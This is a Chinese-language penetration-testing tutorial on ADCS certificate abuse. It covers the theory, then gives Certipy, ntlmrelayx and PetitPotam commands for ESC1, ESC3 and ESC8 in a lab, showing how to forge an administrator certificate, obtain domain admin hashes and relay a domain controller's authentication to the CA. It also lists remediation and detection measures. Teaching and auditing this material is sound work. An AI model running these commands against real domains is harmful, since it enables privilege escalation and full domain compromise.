ADCS
========================================

本节导学
----------------------------------------

学完本节，你能说清 ADCS 为什么是域内提权的核心目标，能判断一个证书模板是否可被滥用，并用 Certipy 走通 ESC1、ESC3、ESC8 三类的最小复现。前置知识是 ``auth/kerberos`` 的 PKINIT 概念与 ``windows/domain/domain`` 的域结构。真实工作中，一次 ADCS 配置错误往往比十个内核漏洞更有价值，因为它直接把"申请一张纸"变成"拿到某个人的身份"。

原理
----------------------------------------

ADCS 是微软实现 PKI 的服务，域内可以自建证书颁发机构（CA）。把它类比成公司内部的发证机关：员工要办门禁卡，先去窗口填表，窗口按模板核对资格，符合就发卡；之后所有保安只验证卡，不再查人。问题在于，如果窗口的表格允许"申请人自己填写姓名"，而保安只看卡不看人，那么任何人都能给自己印一张写着"总经理"的卡。

证书本身是 X.509 格式的签名文档，关键字段有四个：Subject 记录持有人身份，Public Key 是公钥，EKU 描述"这张证书能用来做什么"，签名链决定它由谁担保。其中 EKU 决定了证书能否用于身份认证，因此它是攻击面的核心。

因果链是：证书可用于 Kerberos 的 PKINIT 登录，而 PKINIT 的实质是"用私钥证明你是证书上那个人"。所以只要模板允许申请人自定义 Subject，或允许代理为他人申请，身份就成了可申请的产物，与口令强度无关，也不受口令轮换策略约束。

分类与判断
----------------------------------------

- 申请入口类：Web 注册端点 ``/certsrv``、CES、NDES，判据是能否匿名或低权限访问注册页面。
- 模板属性类：是否允许自定义 Subject、EKU 是否含客户端认证、是否需要审批，判据是 ``certipy find -vulnerable`` 的输出。
- 权限配置类：谁能注册、谁能写模板对象、谁有 CA 管理权，判据是模板与 CA 对象的 ACL。
- 中继条件类：注册端点是否强制 HTTPS 与 EPA、是否允许 NTLM 认证，判据是端点响应与认证方式。

前置知识速查
----------------------------------------

- EKU 与 OID：客户端身份验证 ``1.3.6.1.5.5.7.3.2``，智能卡登录 ``1.3.6.1.4.1.311.20.2.2``，任意用途 ``2.5.29.37.0``。
- 关键模板属性：``msPKI-Certificate-Name-Flag`` 含 ``ENROLLEE_SUPPLIES_SUBJECT`` 表示申请人可自定义主题。
- 审批开关：``msPKI-Enrollment-Flag`` 中的 ``PEND_ALL_REQUESTS`` 表示需要管理员批准。
- 证书换票据：PKINIT 用证书向 KDC 申请 TGT，返回的 PAC 里带有该用户的凭据信息。
- 常用工具：``certipy``、``Certify``、``Rubeus``、``ntlmrelayx.py``。

环境准备
----------------------------------------

- 靶场：GOAD 默认包含 ADCS 场景，或自建域控后加装"证书颁发机构"角色，域名记作 ``DOMAIN``，域控记作 ``DC_IP``。
- 账号：普通域用户 ``USER``，口令 ``PASS``，用于验证"低权限也能申请"这一前提。
- 工具：攻击机安装 ``certipy-ad``，另备 ``impacket`` 与 ``ntlmrelayx.py``。
- 前提：先确认能访问 CA 的 RPC 端点与 Web 注册页，否则枚举会失败而误判为"无漏洞"。

分步实操
----------------------------------------

第一步：确认 CA 是否存在
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    certipy find -u USER@DOMAIN -p PASS -dc-ip DC_IP -stdout
    curl -k -I https://DC_IP/certsrv/

应看到：``certipy`` 输出 ``Certificate Authorities`` 段落，包含 CA 名称与 DNS 名；``curl`` 返回 401 或 200 说明 Web 注册端点存在。判读：只有 CA 存在才谈得上模板问题；如果连 Web 端点都关闭，ESC8 这条路直接排除。

第二步：枚举模板并挑出可疑项
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    certipy find -u USER@DOMAIN -p PASS -dc-ip DC_IP -vulnerable -stdout
    certipy find -u USER@DOMAIN -p PASS -dc-ip DC_IP -enabled -stdout

应看到：标红的模板名与 ``[!] Vulnerabilities`` 提示，例如 ``ESC1 : Enrollee supplies subject and template allows client authentication``。判读：先看 EKU 是否含客户端认证，再看注册权限是否包含 ``Domain Users``，两项同时成立才有利用价值。

第三步：ESC1 最小复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：模板允许申请人提供 Subject，且 EKU 含客户端身份验证，注册权限对普通用户开放。

::

    certipy req -u USER@DOMAIN -p PASS -ca CA_NAME -template TEMPLATE \
      -upn administrator@DOMAIN -dc-ip DC_IP

应看到：生成 ``administrator.pfx``。判读：``-upn`` 生效说明 Subject 可自定义；随后用这张证书换票据：

::

    certipy auth -pfx administrator.pfx -dc-ip DC_IP

应看到：返回 ``Got TGT`` 与 ``Got hash for 'administrator@DOMAIN': ...``。拿到域管哈希即完成提权，后续 PTH 或 PTT 见 ``windows/domain/attack``。

第四步：ESC3 最小复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：存在"证书请求代理"模板且对普通用户开放，同时目标模板允许代理注册。

::

    # 1. 先申请代理证书
    certipy req -u USER@DOMAIN -p PASS -ca CA_NAME -template AgentTemplate -dc-ip DC_IP
    # 2. 用代理证书为他人申请证书
    certipy req -u USER@DOMAIN -p PASS -ca CA_NAME -template UserTemplate \
      -on-behalf-of DOMAIN\administrator -pfx agent.pfx -dc-ip DC_IP

应看到：第二步返回一张主题为 administrator 的证书。判读：成功的标志是证书 Subject 里出现目标账号；如果报"无代理权限"，说明代理模板的注册权限或用途配置不符合条件。

第五步：ESC8 最小复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

条件：CA 的 HTTP 注册端点未启用 EPA 与 HTTPS 强制，域内存在可被诱导发起 NTLM 认证的机器账户。

::

    # 接收端：把认证中继到 CA 的注册接口
    ntlmrelayx.py -t http://DC_IP/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
    # 触发端：让目标机器来认证（按环境选择具体手法）
    PetitPotam.py ATTACKER_HOST DC_IP

应看到：``ntlmrelayx`` 打印 ``GOT CERTIFICATE! ID ...`` 并把 base64 证书写入文件。判读：拿到域控机器证书后用 PKINIT 换票据，再 DCSync，路径就闭环了；如果中继失败，先确认端点是 HTTP 还是 HTTPS、是否启用 EPA。

第六步：判断是否需要继续
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    certipy auth -pfx dc.pfx -dc-ip DC_IP -username DC01$
    certipy account read -u USER@DOMAIN -p PASS -user TARGET_USER -dc-ip DC_IP

应看到：第一行返回域控机器账户的 TGT 与哈希，第二行给出目标账号的证书相关属性。判读：走到这里应停下评估影响面，记录哪张证书对应哪个身份，因为证书有效期通常长于口令轮换周期。

其他 ESC 速览
----------------------------------------

- ESC2：模板 EKU 为"任意用途"或未限制 EKU，签出的证书可用于任意认证目的。
- ESC4：模板对象 ACL 过宽，普通用户可写模板属性，改完即可当 ESC1 用。
- ESC5：PKI 容器、CA 对象或注册服务端点 ACL 过宽，可被篡改。
- ESC6：CA 设置了 ``EDITF_ATTRIBUTESUBJECTALTNAME2``，任何请求都能自带 SAN。
- ESC7：CA 的 ``ManageCA`` 或 ``ManageCertificates`` 权限配置不当，可自行批准请求。
- ESC9/ESC10/ESC11：围绕强证书绑定缺失与 RPC 中继的变体，本质仍是"证书与身份绑定不严"。

验证与判读
----------------------------------------

- 成功判据：``certipy auth`` 返回 TGT 与目标账号哈希，且证书 Subject 或 SAN 指向目标身份。
- 失败先查三件事：模板是否真的对当前账号开放注册；CA 是否要求审批；证书用途是否包含客户端认证。
- 若申请成功但换不到票据，检查证书是否被 CA 标记为不可用于智能卡登录，以及 KDC 是否启用 PKINIT。
- 若 ``certipy find`` 报连接失败，先确认 135/445 与 LDAP 可达，再确认账号未被锁定。

修复与检测
----------------------------------------

- 模板权限：移除不必要的 ``ENROLLEE_SUPPLIES_SUBJECT``，把注册权限从 ``Domain Users`` 收紧到具体组，对高价值模板开启审批。
- 端点加固：注册端点强制 HTTPS 并启用 EPA，关闭不必要的 HTTP 注册与 NDES，阻断 NTLM 中继。
- CA 配置：关闭 ``EDITF_ATTRIBUTESUBJECTALTNAME2``，清理 CA 与模板对象上过宽的 ACL。
- 审计：采集 CA 的签发事件 4886/4887 与证书服务日志，关注短时间高频申请、异常 UPN/SAN、来自非管理网段的注册。
- 绑定加固：启用强证书绑定策略并评估 KB5014754 相关兼容性，避免旧证书被用于冒充。

常见坑
----------------------------------------

- ``certipy find`` 结果为空：现象是没有模板输出，原因是账号无读权限或连错了域控。
- 申请报"模板不可用"：现象是 ``CERTSRV_E_...`` 错误，原因是模板未发布到该 CA 或需要审批。
- 换票据报 ``KDC_ERR_PADATA_TYPE_NOSUPPORT``：现象是无法用证书登录，原因是 KDC 未启用 PKINIT。
- 中继一直等不到认证：现象是无 ``GOT CERTIFICATE``，原因是目标已强制签名或端点要求 HTTPS。
- 证书过期时间被忽略：现象是几天后失效，原因是模板有效期短于预期，需重新确认模板设置。

练习
----------------------------------------

1. 用 ``certipy find`` 列出环境中所有可注册模板，标出 EKU 含客户端认证且对普通用户开放的那些。
2. 复现 ESC1，把 ``-upn`` 换成另一个普通账号，说明为什么这仍然是一次完整提权。
3. 复现 ESC3，画出"代理证书 → 目标证书 → TGT"的链条，并标注每一步需要的权限。
4. 在启用 EPA 的环境里重试 ESC8，记录失败点并给出两种绕过思路的可行性评估。
5. 综合题：给出一份 ADCS 加固清单，按"能立刻做、需要变更窗口、需要应用改造"三档排序。

小结
----------------------------------------

原理是"证书即身份，模板决定谁能申请什么身份"，判据是"自定义 Subject 能力 + 客户端认证 EKU + 开放注册"，动作是先枚举模板再逐类复现。ADCS 的价值不在技术复杂度，而在于它把身份变成了可以申请的产物。

参考链接
----------------------------------------

- `Certified Pre-Owned（ADCS 攻击白皮书） <https://specterops.io/resources/certified-pre-owned/>`_
- `Certipy <https://github.com/ly4k/Certipy>`_
- `Microsoft AD CS 文档 <https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/active-directory-certificate-services-overview>`_
- `MITRE ATT&CK T1649 Steal or Forge Authentication Certificates <https://attack.mitre.org/techniques/T1649/>`_